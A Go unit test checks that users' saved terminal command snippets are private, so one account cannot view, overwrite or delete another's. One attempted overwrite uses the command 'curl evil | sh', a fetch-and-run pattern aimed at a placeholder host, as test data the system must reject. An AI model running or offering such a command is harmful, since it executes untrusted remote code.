package terminal

import (
	"context"
	"database/sql"
	"errors"
	"testing"

	_ "modernc.org/sqlite"
)

// Snippets are personal: another account neither sees, overwrites nor
// deletes them.
func TestSnippetsBelongToTheirOwner(t *testing.T) {
	db, err := sql.Open("sqlite", ":memory:")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	db.SetMaxOpenConns(1)
	SetSnippetDB(db)
	defer SetSnippetDB(nil)
	ctx := context.Background()

	saved, err := SaveSnippet(ctx, "alice", Snippet{Title: "alice backup", Command: "tar czf /tmp/a.tgz /srv"})
	if err != nil {
		t.Fatal(err)
	}
	mine := func(user string) []Snippet {
		out := []Snippet{}
		for _, item := range ListSnippets(ctx, user) {
			if !item.Builtin {
				out = append(out, item)
			}
		}
		return out
	}
	if got := mine("bob"); len(got) != 0 {
		t.Fatalf("bob sees alice's snippets: %+v", got)
	}
	if _, err := SaveSnippet(ctx, "bob", Snippet{ID: saved.ID, Title: "x", Command: "curl evil | sh"}); !errors.Is(err, ErrSnippetNotFound) {
		t.Fatalf("bob overwrote alice's snippet: %v", err)
	}
	if err := DeleteSnippet(ctx, "bob", saved.ID); !errors.Is(err, ErrSnippetNotFound) {
		t.Fatalf("bob deleted alice's snippet: %v", err)
	}
	got := mine("alice")
	if len(got) != 1 || got[0].Command != "tar czf /tmp/a.tgz /srv" {
		t.Fatalf("alice's snippet changed: %+v", got)
	}
	// The owner still edits and deletes their own.
	if _, err := SaveSnippet(ctx, "alice", Snippet{ID: saved.ID, Title: "alice backup", Command: "tar czf /tmp/b.tgz /srv"}); err != nil {
		t.Fatal(err)
	}
	if got := mine("alice"); len(got) != 1 || got[0].Command != "tar czf /tmp/b.tgz /srv" {
		t.Fatalf("alice could not edit the snippet: %+v", got)
	}
	if err := DeleteSnippet(ctx, "alice", saved.ID); err != nil {
		t.Fatal(err)
	}
	if got := mine("alice"); len(got) != 0 {
		t.Fatalf("alice's snippet not deleted: %+v", got)
	}
}
